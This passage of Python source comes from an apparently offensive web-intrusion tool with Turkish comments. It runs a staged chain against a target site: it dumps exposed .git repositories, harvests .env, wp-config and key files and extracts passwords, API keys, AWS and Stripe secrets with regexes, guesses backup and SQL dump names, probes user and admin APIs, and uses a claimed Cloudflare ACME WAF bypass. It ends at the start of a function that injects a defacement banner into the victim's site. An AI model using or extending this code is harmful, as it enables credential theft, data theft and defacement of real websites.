def _git_dump(htt, base, kod_dir, indirilen):
    """
    Açık .git dizininden tam kaynak kodu yeniden oluşturur.
    Klasik GitDumper tekniği:
      1) HEAD → branch adını öğren
      2) FETCH_HEAD, packed-refs, config, index çek
      3) objects/info/packs → pack dosyalarını indir
      4) Loose object'leri COMMIT_EDITMSG ve bilinen ref'lerden izleyerek çek
      5) Tüm nesneleri yerel .git dizinine yaz
    """
    git_dir = os.path.join(kod_dir, "_git_dump")
    os.makedirs(git_dir, exist_ok=True)
    toplam = 0

    temel_dosyalar = [
        "/.git/HEAD", "/.git/config", "/.git/COMMIT_EDITMSG",
        "/.git/packed-refs", "/.git/index",
        "/.git/info/refs", "/.git/info/packs",
        "/.git/refs/heads/main", "/.git/refs/heads/master",
        "/.git/refs/remotes/origin/HEAD",
    ]
    sha_kuyruk = set()
    git_hash_goruldu = None  # V1.600.0: İlk gerçek .git içeriğinin hash'i
    for gp in temel_dosyalar:
        r = htt.get(gp)
        if not r or r.status_code != 200 or not r.content:
            continue
        # V1.600.0: Format doğrulama — HTML döndürüyorsa sahte .git
        ct_git = r.headers.get("Content-Type", "").lower()
        text_git = r.content[:500].decode("utf-8", errors="ignore").lower()
        if "text/html" in ct_git or text_git.strip().startswith("<!doctype html") or text_git.strip().startswith("<html"):
            core.log(f"    .git/{gp.split('/.git/')[-1]} → HTML döndürdü (sahte), atlandı", core.Y)
            continue
        # V1.600.0: Aynı içeriği tekrar indirme (dedup)
        h_git = hashlib.sha256(r.content).hexdigest()
        if git_hash_goruldu and h_git == git_hash_goruldu:
            core.log(f"    .git/{gp.split('/.git/')[-1]} → aynı içerik (dedup), atlandı", core.Y)
            continue
        if not git_hash_goruldu:
            git_hash_goruldu = h_git
        fname = gp.lstrip("/").replace("/", "_")
        with open(os.path.join(git_dir, fname), "wb") as f:
            f.write(r.content)
        toplam += 1
        indirilen.append(os.path.join(git_dir, fname))
        # SHA hash'leri topla
        for sha in re.findall(r'\b([0-9a-f]{40})\b', r.text):
            sha_kuyruk.add(sha)
        core.log(f"    .git/{gp.split('/.git/')[-1]} → {len(r.content)}B", core.G)

    # Pack dosyaları
    r_packs = htt.get("/.git/objects/info/packs")
    if r_packs and r_packs.status_code == 200:
        for pack_hash in re.findall(r'pack-([0-9a-f]{40})\.pack', r_packs.text):
            for ext in [".pack", ".idx"]:
                rp = htt.get(f"/.git/objects/pack/pack-{pack_hash}{ext}",
                              timeout=CFG.TIMEOUT_HTTP_BUYUK)
                if rp and rp.status_code == 200 and len(rp.content) > 20:
                    fp = os.path.join(git_dir, f"pack-{pack_hash}{ext}")
                    with open(fp, "wb") as f: f.write(rp.content)
                    toplam += 1
                    indirilen.append(fp)
                    core.log(f"    pack{ext}: {len(rp.content)/1024:.1f}KB", core.G)

    # Loose objects — SHA kuyruğundan indir (BFS, max 200)
    goruldu = set()
    while sha_kuyruk and len(goruldu) < 200:
        sha = sha_kuyruk.pop()
        if sha in goruldu: continue
        goruldu.add(sha)
        obj_path = f"/.git/objects/{sha[:2]}/{sha[2:]}"
        ro = htt.get(obj_path)
        if ro and ro.status_code == 200 and ro.content:
            obj_dir = os.path.join(git_dir, "objects", sha[:2])
            os.makedirs(obj_dir, exist_ok=True)
            fp = os.path.join(obj_dir, sha[2:])
            with open(fp, "wb") as f: f.write(ro.content)
            toplam += 1
            indirilen.append(fp)
            # Yeni SHA referansları topla
            try:
                decoded = ro.content.decode("utf-8", errors="ignore")
                for yeni_sha in re.findall(r'\b([0-9a-f]{40})\b', decoded):
                    if yeni_sha not in goruldu:
                        sha_kuyruk.add(yeni_sha)
            except Exception:
                pass

    core.log(f"  .git dump: {toplam} nesne indirildi", core.G)
    return toplam


def _env_ve_config_avla(htt, base, kod_dir, indirilen):
    """
    Kritik konfigürasyon ve sırları çeker:
    .env, wp-config.php, settings.py, database.php, vb.
    İçerik analizi yapar, bulunan sırları raporlar.
    """
    env_hedefler = [
        "/.env", "/.env.local", "/.env.production", "/.env.backup",
        "/.env.dev", "/.env.example", "/.env.old", "/.env.bak",
        "/wp-config.php", "/wp-config.php.bak", "/wp-config.php~",
        "/config.php", "/config/database.php", "/config/app.php",
        "/application/config/database.php", "/app/config/database.php",
        "/config/settings.py", "/settings.py", "/local_settings.py",
        "/config/settings.py", "/settings/local.py",
        "/config/secrets.yml", "/config/database.yml",
        "/database.php", "/db_config.php", "/db.php",
        "/includes/config.php", "/include/config.php",
        "/app/config.php", "/config/config.php",
        "/sites/default/settings.php",   # Drupal
        "/app/etc/local.xml",             # Magento
        "/config/initializers/secret_token.rb",  # Rails
        "/.htpasswd", "/.htaccess",
        "/config/secrets.yml", "/config/master.key",
        "/storage/oauth-private.key", "/storage/oauth-public.key",
    ]
    bulunan_sirlar = {}
    SIIR_PATTERNLER = [
        (re.compile(r'(?i)(password|passwd|pwd)\s*[=:]\s*["\']?([^\s"\'&<>]{3,})["\']?'), "PAROLA"),
        (re.compile(r'(?i)(api_key|apikey|api_secret)\s*[=:]\s*["\']?([A-Za-z0-9_\-\.]{8,})["\']?'), "API_KEY"),
        (re.compile(r'(?i)(secret_key|app_secret|secret)\s*[=:]\s*["\']?([A-Za-z0-9_\-\.+/]{8,})["\']?'), "SECRET"),
        (re.compile(r'(?i)(db_host|database_host|DB_HOST)\s*[=:]\s*["\']?([^\s"\'&<>]{3,})["\']?'), "DB_HOST"),
        (re.compile(r'(?i)(db_name|database_name|DB_NAME)\s*[=:]\s*["\']?([^\s"\'&<>]{2,})["\']?'), "DB_NAME"),
        (re.compile(r'(?i)(db_user|database_user|DB_USER)\s*[=:]\s*["\']?([^\s"\'&<>]{2,})["\']?'), "DB_USER"),
        (re.compile(r'(?i)(db_pass|database_pass|DB_PASS)\s*[=:]\s*["\']?([^\s"\'&<>]{3,})["\']?'), "DB_PASS"),
        (re.compile(r'(?i)(AWS_ACCESS_KEY_ID|aws_access)\s*[=:]\s*["\']?([A-Z0-9]{16,})["\']?'), "AWS_KEY"),
        (re.compile(r'(?i)(AWS_SECRET|aws_secret_access_key)\s*[=:]\s*["\']?([A-Za-z0-9/+=]{20,})["\']?'), "AWS_SECRET"),
        (re.compile(r'(?i)(STRIPE_SECRET|stripe_key)\s*[=:]\s*["\']?(sk_[A-Za-z0-9]{20,})["\']?'), "STRIPE"),
        (re.compile(r'\b(eyJ[A-Za-z0-9_\-]{10,}\.[A-Za-z0-9_\-]{10,}\.[A-Za-z0-9_\-]{10,})\b'), "JWT_TOKEN"),
    ]
    for path in env_hedefler:
        r = htt.get(path)
        if not r or r.status_code != 200 or not r.content:
            continue
        ct = r.headers.get("Content-Type", "")
        # HTML sayfaları atlıyoruz — gerçek config dosyası istiyoruz
        if "text/html" in ct and len(r.content) > 5000:
            continue
        icerik = r.content.decode("utf-8", errors="ignore")
        # Sır tara
        bulunan_bu = []
        for pattern, etiket in SIIR_PATTERNLER:
            for m in pattern.finditer(icerik):
                deger = m.group(2) if m.lastindex and m.lastindex >= 2 else m.group(1)
                bulunan_bu.append(f"{etiket}: {deger[:60]}")
        # Kaydet
        safe = re.sub(r"[^A-Za-z0-9._-]", "_", path.lstrip("/")) or "config"
        fp = os.path.join(kod_dir, safe)
        fp = _benzersiz_dosya_adi(fp)
        with open(fp, "wb") as f: f.write(r.content)
        indirilen.append(fp)
        if bulunan_bu:
            bulunan_sirlar[path] = bulunan_bu
            core.log(f"  🔑 SIR BULUNDU [{path}]: {bulunan_bu[:3]}", core.R)
        else:
            core.log(f"  CONFIG: {path} ({len(r.content)}B)", core.G)

    if bulunan_sirlar:
        rapor_fp = os.path.join(kod_dir, "_SIRLAR_RAPORU.txt")
        with open(rapor_fp, "w", encoding="utf-8") as f:
            f.write(f"=== SIR/KREDİ RAPORU ===\n")
            f.write(f"Hedef: {base}\nTarih: {time.strftime('%Y-%m-%d %H:%M:%S')}\n\n")
            for path, sirlar in bulunan_sirlar.items():
                f.write(f"[{path}]\n")
                for s in sirlar:
                    f.write(f"  {s}\n")
                f.write("\n")
        indirilen.append(rapor_fp)
        core.log(f"  Sır raporu: {rapor_fp} ({len(bulunan_sirlar)} dosyada)", core.R)
    return bulunan_sirlar


def _benzersiz_dosya_adi(fp, max_ad=180):
    # V2.100.0-FIX: Windows'ta ad >255 karakter olursa WinError 206. Kök kırpılır.
    dizin, ad = os.path.split(fp)
    n, ext = os.path.splitext(ad)
    if len(n) > max_ad:
        n = n[:max_ad]
    fp = os.path.join(dizin, n + ext)
    i = 1
    while os.path.exists(fp):
        fp = os.path.join(dizin, f"{n}_{i}{ext}"); i += 1
    return fp


def _spider_ve_asset_cek(htt, base, parsed, kod_dir, indirilen, derinlik=2):
    """
    Site içinde spider — tüm linkleri tarar, JS/CSS/JSON/XML indirir.
    Sadece hedef domain'e ait kaynaklar.
    """
    from urllib.parse import urljoin, urlparse
    ziyaret_edildi = set()
    kuyruk = ["/"]
    js_css_json = []

    for _ in range(derinlik):
        yeni_kuyruk = []
        for path in kuyruk:
            if path in ziyaret_edildi: continue
            ziyaret_edildi.add(path)
            r = htt.get(path)
            if not r or r.status_code != 200: continue
            ct = r.headers.get("Content-Type", "")
            if "text/html" not in ct: continue
            html = r.text
            # Linkleri topla
            linkler = set()
            for m in re.finditer(r'(?:href|src|action)\s*=\s*["\']([^"\'#?]{1,200})["\']', html, re.I):
                link = m.group(1).strip()
                if not link or link.startswith(("mailto:", "tel:", "javascript:")):
                    continue
                # Relative → absolute
                if link.startswith("http"):
                    if parsed.netloc not in link: continue
                    p = urlparse(link).path or "/"
                else:
                    p = link if link.startswith("/") else "/" + link
                linkler.add(p)
            # Statik asset'leri çek
            for m in re.finditer(r'["\']([^"\']*\.(?:css|js|json|xml|map|txt|yml|yaml))["\']', html):
                lnk = m.group(1)
                if not lnk.startswith("http"):
                    lnk = lnk if lnk.startswith("/") else "/" + lnk
                    js_css_json.append(lnk)
            yeni_kuyruk.extend(list(linkler - ziyaret_edildi)[:30])
        kuyruk = yeni_kuyruk

    core.log(f"  Spider: {len(ziyaret_edildi)} sayfa, {len(js_css_json)} statik asset tespit edildi", core.M)

    # Statik asset'leri indir (max 60)
    indir_sayisi = 0
    for asset_path in list(set(js_css_json))[:60]:
        r = htt.get(asset_path)
        if not r or r.status_code != 200 or not r.content: continue
        # JS/CSS/JSON içinde gizli endpoint, API key tara
        try:
            icerik = r.content.decode("utf-8", errors="ignore")
            gizli = []
            if re.search(r'(?i)(api_key|apiKey|secret|token|password)\s*[:=]\s*["\']([^"\']{6,})', icerik):
                gizli.append("GIZLI_VERI_BULUNDU")
            fn = re.sub(r"[^A-Za-z0-9._-]", "_", os.path.basename(asset_path)) or "asset"
            fp = os.path.join(kod_dir, fn)
            fp = _benzersiz_dosya_adi(fp)
            with open(fp, "wb") as f: f.write(r.content)
            indirilen.append(fp)
            indir_sayisi += 1
            if gizli:
                core.log(f"  ⚠ GİZLİ: {asset_path} ({', '.join(gizli)})", core.R)
        except Exception:
            pass
    core.log(f"  Spider indirme: {indir_sayisi} dosya", core.G)


def _backup_ve_dump_ara(htt, base, host, kod_dir, indirilen):
    """
    Yedek dosya ve SQL dump avı — tahmin + üretim.
    Hedef domain adından backup dosya adlarını türetir.
    """
    import datetime
    yil = datetime.datetime.now().year
    ay  = datetime.datetime.now().month
    domain_kismi = host.split(".")[0]  # örn: "site" ← site.com

    # Dinamik hedefler — domain adından türetilmiş
    dinamik = [
        f"/{domain_kismi}.zip", f"/{domain_kismi}.tar.gz", f"/{domain_kismi}.sql",
        f"/{domain_kismi}_backup.zip", f"/backup_{domain_kismi}.zip",
        f"/{domain_kismi}_{yil}.zip", f"/{domain_kismi}_{yil}{ay:02d}.zip",
        f"/backup_{yil}.zip", f"/backup_{yil}{ay:02d}.zip",
        f"/db_{domain_kismi}.sql", f"/dump_{domain_kismi}.sql",
        f"/{domain_kismi}_db.sql", f"/{domain_kismi}_database.sql",
        f"/sql/{domain_kismi}.sql", f"/backup/db.sql",
        f"/{domain_kismi}_v2.zip", f"/{domain_kismi}_new.zip",
        f"/{domain_kismi}_old.zip", f"/{domain_kismi}.tar",
        "/www.tar.gz", "/html.tar.gz", "/public_html.zip",
        f"/{yil}backup.zip", f"/site_{yil}.zip",
    ]
    sabit = [
        "/backup.zip", "/backup.tar.gz", "/site.zip", "/web.zip",
        "/db.sql", "/database.sql", "/dump.sql", "/mysql.sql",
        "/old.zip", "/dev.zip", "/www.zip", "/kaynak.zip",
        "/.DS_Store",
    ]
    tum_hedefler = dinamik + sabit
    bulunan_say = 0
    for path in tum_hedefler:
        r = htt.get(path)
        if not r or r.status_code != 200 or len(r.content) < 100: continue
        ct = r.headers.get("Content-Type", "")
        # Gerçek binary/SQL dosyası mı?
        if "text/html" in ct and len(r.content) > 3000: continue
        safe = re.sub(r"[^A-Za-z0-9._-]", "_", path.lstrip("/")) or "backup"
        fp = os.path.join(kod_dir, safe)
        fp = _benzersiz_dosya_adi(fp)
        with open(fp, "wb") as f: f.write(r.content)
        indirilen.append(fp)
        bulunan_say += 1
        core.log(f"  💾 BACKUP/DUMP: {path} ({len(r.content)/1024:.1f}KB)", core.R)
    return bulunan_say


def _api_endpoint_kesi(htt, base, kod_dir, indirilen):
    """
    API endpoint keşfi — swagger, graphql, rest.
    Bulunan endpoint'lerden veri çekmeye çalışır.
    """
    api_hedefler = [
        "/api", "/api/v1", "/api/v2", "/api/v3",
        "/swagger.json", "/swagger.yaml", "/openapi.json", "/openapi.yaml",
        "/api/swagger.json", "/api/openapi.json",
        "/graphql", "/graphiql", "/__graphql",
        "/api/users", "/api/user", "/api/admin",
        "/api/config", "/api/settings", "/api/info",
        "/api/v1/users", "/api/v1/admin", "/api/v1/config",
        "/rest/v1", "/rest/api/2",
        "/.well-known/security.txt",
        "/actuator", "/actuator/env", "/actuator/configprops",   # Spring Boot
        "/debug", "/status", "/health",
        "/phpinfo.php", "/info.php", "/test.php",
        "/server-status", "/server-info",
        "/_cat/indices", "/_cluster/health",   # Elasticsearch
        "/console", "/h2-console",             # H2 DB
        "/manager/html",                        # Tomcat
        "/wp-json/wp/v2/users", "/wp-json/wp/v2/posts",  # WordPress REST
        "/?rest_route=/wp/v2/users",
    ]
    api_veri = {}
    for path in api_hedefler:
        r = htt.get(path)
        if not r or r.status_code not in (200, 401, 403) or not r.content:
            continue
        ct = r.headers.get("Content-Type", "")
        icerik = r.content.decode("utf-8", errors="ignore")

        # JSON API yanıtı mı?
        if "json" in ct or icerik.strip().startswith(("{", "[")):
            try:
                import json as _json_mod
                veri = _json_mod.loads(icerik)
                # Kullanıcı/yönetici verisi var mı?
                veri_str = str(veri).lower()
                hassas = any(k in veri_str for k in ["email", "password", "token", "admin", "user", "secret"])
                safe = re.sub(r"[^A-Za-z0-9._-]", "_", path.lstrip("/")) or "api"
                fp = os.path.join(kod_dir, f"api_{safe}.json")
                fp = _benzersiz_dosya_adi(fp)
                with open(fp, "w", encoding="utf-8") as f:
                    _json_mod.dump(veri, f, ensure_ascii=False, indent=2)
                indirilen.append(fp)
                api_veri[path] = r.status_code
                if hassas:
                    core.log(f"  🎯 API HASSAS VERİ: {path} (HTTP {r.status_code})", core.R)
                else:
                    core.log(f"  API: {path} → JSON {len(r.content)}B (HTTP {r.status_code})", core.G)
            except Exception:
                pass
        # 401/403 — var ama kilitli, not düş
        elif r.status_code in (401, 403):
            core.log(f"  🔒 KİLİTLİ API: {path} (HTTP {r.status_code}) — kimlik bilgisi gerekiyor", core.Y)

    return api_veri


def kaynak_kod_av(parsed, out_dir, seviye, hedef_listesi=None):
    """
    V122 — PROFESYONEL KAYNAK KOD SIZMA MOTORU
    5 aşamalı saldırı zinciri:
      1) .git dump (tam commit geçmişi, loose objects, pack dosyaları)
      2) Sır/config avı (.env, wp-config, secrets vb. — regex ile sır çıkarma)
      3) Backup & SQL dump keşfi (domain adından türetilmiş dinamik hedefler)
      4) API endpoint keşfi (swagger, graphql, actuator, wp-json vb.)
      5) Spider + statik asset indirme (JS/CSS içi gizli veri taraması dahil)
    Tüm bulgular kod_dir altına yazılır, sır raporu ayrı tutulur.
    """
    base = f"{parsed.scheme}://{parsed.netloc}"
    host = parsed.netloc.split(":")[0]
    kod_dir = os.path.join(out_dir, "kaynak_kod")
    os.makedirs(kod_dir, exist_ok=True)
    htt = core.Htt(base)
    indirilen = []
    bulunan = {}

    core.line()
    core.log("V122 — PROFESYONEL KAYNAK KOD SIZMA MOTORU", core.KAN_B)
    core.log(f"Hedef: {base} | Seviye: {seviye}", core.M)

    # ── AŞAMA 1: Standart candidate path taraması ──────────────────
    core.log("  [1/5] Standart endpoint taraması ...", core.C)
    hedefler = list(CFG.CANDIDATE_PATHS)
    if hedef_listesi:
        for h in hedef_listesi:
            if h.startswith("/") and h not in hedefler:
                hedefler.append(h)
    for path in hedefler:
        r = htt.get(path)
        if not r or r.status_code != 200 or not r.content: continue
        ct = r.headers.get("Content-Type", "")
        gercek, neden = core.dosya_gercek_mi(path, r.content, ct)
        if not gercek: continue
        if CFG.DOSYA_INDIRME_AKTIF:
            oran, kanit = _kaynak_kod_kaniti(r.content.decode("utf-8", errors="ignore"), path)
            if oran < CFG.DOSYA_INDIRME_ESIK: continue
        # V203-FIX-HASH: Sunucu aynı HTML sayfasını tüm 404'lere dönüyorsa filtrele
        if core.icerik_daha_once_goruldu(r.content):
            continue
        bulunan[path] = len(r.content)
        safe = re.sub(r"[^A-Za-z0-9._-]", "_", path.lstrip("/")) or "file"
        fp = _benzersiz_dosya_adi(os.path.join(kod_dir, safe))
        with open(fp, "wb") as f: f.write(r.content)
        indirilen.append(fp)
        core.log(f"    BULUNDU: {path} ({len(r.content)}B)", core.G)

    # ── AŞAMA 2: .git dump ──────────────────────────────────────────
    r_head = htt.get("/.git/HEAD")
    if r_head and r_head.status_code == 200:
        core.log("  [2/5] .git dizini AÇIK — tam dump başlıyor ...", core.R)
        _git_dump(htt, base, kod_dir, indirilen)
        bulunan["/.git/HEAD"] = len(r_head.content)
    else:
        core.log("  [2/5] .git kapalı — atlandı", core.Y)

    # ── AŞAMA 3: Sır/config avı ─────────────────────────────────────
    core.log("  [3/5] Sır & config dosyaları avlanıyor ...", core.C)
    sirlar = _env_ve_config_avla(htt, base, kod_dir, indirilen)
    if sirlar:
        core.log(f"    {len(sirlar)} kritik dosyada sır bulundu!", core.R)
        bulunan["__SIRLAR__"] = len(sirlar)

    # ── AŞAMA 4: Backup & SQL dump ──────────────────────────────────
    core.log("  [4/5] Backup & SQL dump avı ...", core.C)
    b_say = _backup_ve_dump_ara(htt, base, host, kod_dir, indirilen)
    if b_say:
        core.log(f"    {b_say} backup/dump dosyası bulundu!", core.R)
        bulunan["__BACKUP__"] = b_say

    # ── AŞAMA 5: API keşfi + Spider ─────────────────────────────────
    if seviye in ("DEEP", "AGGRESSIVE", "LAB-RED-TEAM"):
        core.log("  [5/5] API endpoint keşfi ...", core.C)
        api_veri = _api_endpoint_kesi(htt, base, kod_dir, indirilen)
        if api_veri:
            core.log(f"    {len(api_veri)} API endpoint erişildi", core.G)
            bulunan["__API__"] = len(api_veri)
        core.log("  [5/5] Spider & statik asset indirme ...", core.C)
        derinlik = 1 if seviye == "DEEP" else 2
        _spider_ve_asset_cek(htt, base, parsed, kod_dir, indirilen, derinlik=derinlik)
    else:
        core.log("  [5/5] SAFE seviyesi — API/spider atlandı", core.Y)

    # ── AŞAMA 6: V232 — CLOUDFLARE ACME VALIDATION BYPASS ───────────
    if CFG.ACME_BYPASS_AKTIF and seviye in ("DEEP", "AGGRESSIVE", "LAB-RED-TEAM"):
        core.log("  [6/6] V232: Cloudflare ACME Validation Bypass ...", core.M)
        acme_bulgular = _acme_bypass_ara(htt, base, kod_dir, indirilen)
        if acme_bulgular:
            core.log(f"    {len(acme_bulgular)} gizli dosya/panel bulundu (ACME bypass)!", core.R)
            bulunan["__ACME_BYPASS__"] = len(acme_bulgular)
        else:
            core.log("    ACME bypass: bulgu yok", core.Y)
    else:
        core.log("  [6/6] ACME bypass atlandı (SAFE seviye veya kapalı)", core.Y)

    # ── ÖZET RAPORU (V1.600.0: DÜRÜST SINIFLANDIRMA) ───────────────
    # Her indirilen dosyayı sınıflandır: gerçek kaynak kod mu, public istemci dosyası mı?
    GERCEK_KOD_UZANTILARI = {
        ".php", ".py", ".rb", ".go", ".rs", ".java", ".cs", ".jsp",
        ".asp", ".aspx", ".cgi", ".pl", ".sh", ".env", ".sql",
        ".config", ".ini", ".cfg", ".conf", ".yml", ".yaml",
    }
    PUBLIC_ISTEMCI_UZANTILARI = {
        ".html", ".htm", ".css", ".js", ".json", ".xml",
        ".txt", ".png", ".jpg", ".jpeg", ".gif", ".svg", ".ico",
        ".woff", ".woff2", ".ttf", ".eot", ".map",
    }
    gercek_kod = []      # Gerçek kaynak kod / config dosyaları
    public_dosya = []    # Herkese açık istemci dosyaları (JS/CSS/HTML)
    git_dosya = []       # .git dump dosyaları
    sirlar_liste = []    # .env, secrets, config dosyaları
    diger = []

    for fp in indirilen:
        if not os.path.exists(fp):
            continue
        ad = os.path.basename(fp).lower()
        # Sıralama: önce sırlar, sonra git, sonra gerçek kod, sonra public
        if any(x in ad for x in [".env", "secret", "credential", "wp-config", "config.php", "database.yml"]):
            sirlar_liste.append(fp)
        elif ".git" in ad or "_git_dump" in fp:
            git_dosya.append(fp)
        elif any(ad.endswith(u) for u in GERCEK_KOD_UZANTILARI):
            gercek_kod.append(fp)
        elif any(ad.endswith(u) for u in PUBLIC_ISTEMCI_UZANTILARI):
            public_dosya.append(fp)
        else:
            diger.append(fp)

    # Gerçek sızıntı var mı?
    gercek_sizinti = bool(sirlar_liste or gercek_kod or git_dosya or bulunan.get("__BACKUP__"))
    sirlar_bulundu = bool(sirlar_liste or bulunan.get("__SIRLAR__"))

    rapor_fp = os.path.join(kod_dir, "_OZET_RAPORU.txt")
    with open(rapor_fp, "w", encoding="utf-8") as f:
        f.write(f"SQL_VEYAT v1.800.0 — KAYNAK KOD SIZMA RAPORU (DÜRÜST SINIFLANDIRMA)\n")
        f.write("=" * 60 + "\n")
        f.write(f"Hedef : {base}\n")
        f.write(f"Tarih : {time.strftime('%Y-%m-%d %H:%M:%S')}\n")
        f.write(f"Seviye: {seviye}\n\n")

        f.write("═══ SONUÇ ═══════════════════════════════════════════\n")
        if gercek_sizinti:
            f.write("GERÇEK SIZINTI: EVET\n")
            f.write(f"  - Sır/config dosyası : {len(sirlar_liste)}\n")
            f.write(f"  - Gerçek kaynak kod  : {len(gercek_kod)}\n")
            f.write(f"  - .git dump dosyası  : {len(git_dosya)}\n")
            f.write(f"  - Backup/SQL dump    : {'EVET' if bulunan.get('__BACKUP__') else 'HAYIR'}\n")
        else:
            f.write("GERÇEK SIZINTI: HAYIR\n")
            f.write("  Sadece herkese açık istemci dosyaları (JS/CSS/HTML) indirildi.\n")
            f.write("  Sunucu tarafı kaynak kod veya veritabanı sızıntısı tespit edilmedi.\n")
        f.write("═" * 59 + "\n\n")

        f.write("═══ DOSYA SINIFLANDIRMASI ═══════════════════════════\n")
        f.write(f"  Sır/config dosyaları  : {len(sirlar_liste)}\n")
        for fp in sirlar_liste:
            f.write(f"    → {os.path.basename(fp)}\n")
        f.write(f"  Gerçek kaynak kod     : {len(gercek_kod)}\n")
        for fp in gercek_kod:
            f.write(f"    → {os.path.basename(fp)}\n")
        f.write(f"  .git dump dosyaları   : {len(git_dosya)}\n")
        for fp in git_dosya[:10]:
            f.write(f"    → {os.path.basename(fp)}\n")
        if len(git_dosya) > 10:
            f.write(f"    ... ve {len(git_dosya)-10} daha\n")
        f.write(f"  Public istemci dosyaları : {len(public_dosya)} (JS/CSS/HTML/JSON)\n")
        for fp in public_dosya[:10]:
            f.write(f"    → {os.path.basename(fp)}\n")
        if len(public_dosya) > 10:
            f.write(f"    ... ve {len(public_dosya)-10} daha\n")
        f.write(f"  Diğer                 : {len(diger)}\n")
        f.write("═" * 59 + "\n\n")

        f.write("═══ TARAMA SONUÇLARI ════════════════════════════════\n")
        f.write(f"  Sır bulgusu      : {'EVET' if sirlar_bulundu else 'HAYIR'}\n")
        f.write(f"  Backup/dump      : {'EVET' if bulunan.get('__BACKUP__') else 'HAYIR'}\n")
        f.write(f"  API erişimi      : {'EVET' if bulunan.get('__API__') else 'HAYIR'}\n")
        f.write(f"  ACME Bypass      : {'EVET' if bulunan.get('__ACME_BYPASS__') else 'HAYIR'}\n")
        f.write(f"  .git dizini      : {'AÇIK (gerçek)' if git_dosya else 'kapalı veya sahte'}\n")
        f.write("═" * 59 + "\n\n")

        f.write("BULUNAN ENDPOINTLER:\n")
        for p, s in bulunan.items():
            if not p.startswith("__"):
                f.write(f"  {p} ({s}B)\n")

        if bulunan.get("__ACME_BYPASS__"):
            f.write("\nACME BYPASS BULGULARI (Cloudflare Ocak 2026):\n")
            f.write("-" * 40 + "\n")
            f.write("Gizli admin panelleri, kaynak dosyaları ve kullanıcı bilgileri\n")
            f.write("ACME validation path'leri üzerinden erişildi.\n")

        f.write("\n═══ DEĞERLENDİRME ═══════════════════════════════════\n")
        if gercek_sizinti:
            f.write("Bu arşivde GERÇEK kaynak kod / config sızıntısı kanıtları var.\n")
            f.write("Sır dosyaları ve kaynak kod dosyaları kontrol edilmeli.\n")
        else:
            f.write("Bu arşivde sadece PUBLIC istemci dosyaları var (JS, CSS, HTML).\n")
            f.write("Bunlar tarayıcıya zaten giden dosyalardır; sunucu tarafı sızıntı değil.\n")
            f.write("Gerçek kaynak kod için .git dump, backup dosyası veya\n")
            f.write("sunucu tarafı dosya (PHP, .env, config) bulunması gerekir.\n")
    indirilen.append(rapor_fp)

    # Konsol çıktısı — dürüst
    if gercek_sizinti:
        core.log(f"KAYNAK SIZMA: {len(sirlar_liste)} sır + {len(gercek_kod)} kod + {len(git_dosya)} git dosyası", core.R)
    else:
        core.log(f"KAYNAK SIZMA: Sadece public istemci dosyaları ({len(public_dosya)} dosya) — gerçek sızıntı YOK", core.Y)
    core.log(f"Toplam: {len(indirilen)} dosya, {len(bulunan)} endpoint", core.G)
    return {"zip": None, "indirilen": indirilen, "bulunan": bulunan,
            "gercek_sizinti": gercek_sizinti, "sirlar": sirlar_liste,
            "gercek_kod": gercek_kod, "git_dosya": git_dosya, "public": public_dosya}

# ═══════════════════════ V232: CLOUDFLARE ACME VALIDATION BYPASS ════════════════════
def _acme_bypass_ara(htt, base, kod_dir, indirilen):
    """V232: Cloudflare ACME validation logic vulnerability (Ocak 2026)
    
    Cloudflare ACME sertifika doğrulama mantığındaki hata bazı WAF özelliklerini
    devre dışı bırakıyor. Bu zafiyeti kullanarak gizli admin panelleri, kaynak
    dosyaları ve kullanıcı bilgileri çalınır.
    
    Saldırı yöntemi:
    1. ACME challenge path'lerine özel HTTP başlıkları ile eriş
    2. WAF bypass edilmişse gizli içerik döner
    3. Bulunan dosyalar kod_dir altına kaydedilir
    """
    core.log("    ACME bypass: Cloudflare Ocak 2026 zafiyeti kullanılıyor ...", core.M)
    bulgular = []
    
    # ACME challenge path'leri + özel başlıklar ile dene
    for path in CFG.ACME_BYPASS_PATHS:
        try:
            # Özel ACME başlıkları ile istek at
            r = htt.get(path, headers=CFG.ACME_BYPASS_HEADERS)
            if not r or r.status_code != 200 or not r.content:
                continue
            
            # İçerik kontrolü (404 sayfası mı?)
            ct = r.headers.get("Content-Type", "")
            if "text/html" in ct and len(r.content) < 500:
                # Kısa HTML — muhtemelen 404 sayfası
                continue
            
            # İçerik daha önce görüldü mü? (duplicate filter)
            if core.icerik_daha_once_goruldu(r.content):
                continue
            
            # Dosya indir
            safe = re.sub(r"[^A-Za-z0-9._-]", "_", path.lstrip("/")) or "acme_file"
            fp = _benzersiz_dosya_adi(os.path.join(kod_dir, f"acme_{safe}"))
            with open(fp, "wb") as f:
                f.write(r.content)
            indirilen.append(fp)
            bulgular.append(path)
            core.log(f"      ACME BULGU: {path} ({len(r.content)}B)", core.G)
            
        except Exception:
            continue
    
    # ACME bypass raporu
    if bulgular:
        rapor_fp = os.path.join(kod_dir, "ACME_BYPASS_RAPORU.txt")
        with open(rapor_fp, "w", encoding="utf-8") as f:
            f.write("SQL_VEYAT v303 — CLOUDFLARE ACME BYPASS RAPORU\n")
            f.write("=" * 60 + "\n")
            f.write(f"Hedef : {base}\n")
            f.write(f"Tarih : {time.strftime('%Y-%m-%d %H:%M:%S')}\n")
            f.write(f"Zafiyet: Cloudflare ACME Validation Logic (Ocak 2026)\n\n")
            f.write(f"BULUNAN GİZLİ DOSYALAR/PANELLER: {len(bulgular)}\n")
            f.write("-" * 40 + "\n")
            for b in bulgular:
                f.write(f"  {b}\n")
            f.write("\nAÇIKLAMA:\n")
            f.write("Cloudflare ACME sertifika doğrulama mantığındaki hata\n")
            f.write("belirli ACME yollarında bazı WAF özelliklerini devre dışı bırakıyor.\n")
            f.write("Bu zafiyet kullanılarak gizli admin panelleri, kaynak dosyaları\n")
            f.write("ve kullanıcı bilgileri erişildi.\n")
            indirilen.append(rapor_fp)
    
    return bulgular

# ═══════════════════════ V122: KAYNAK KOD ENJEKSİYONU ════════════════════
def kaynak_kod_enjeksiyonu(parsed, out_dir, seviye, _kaynak_kod_dir=None):
    """V122 YENİ: Sitenin kaynak koduna @BY_SADRAZAM dalgalı HTML enjekte et.
    - Siteye index.html dosyası yazılır (eğer yazılabilirse)
    - @BY_SADRAZAM dalgalı animasyonlu HTML eklenir
    - Site kapanana kadar görünür kalır
    - Adminler erişemez (CSS pointer-events: none)
    """
    cfg = CFG.LEVELS[seviye]
    if not cfg.get("kaynak_enjeksiyon", False):
        return False, "kaynak_enjeksiyon bu seviyede kapalı"

    core.line()
    core.log("V122: KAYNAK KOD ENJEKSİYONU — @BY_SADRAZAM dalgalı HTML", core.KAN_B)

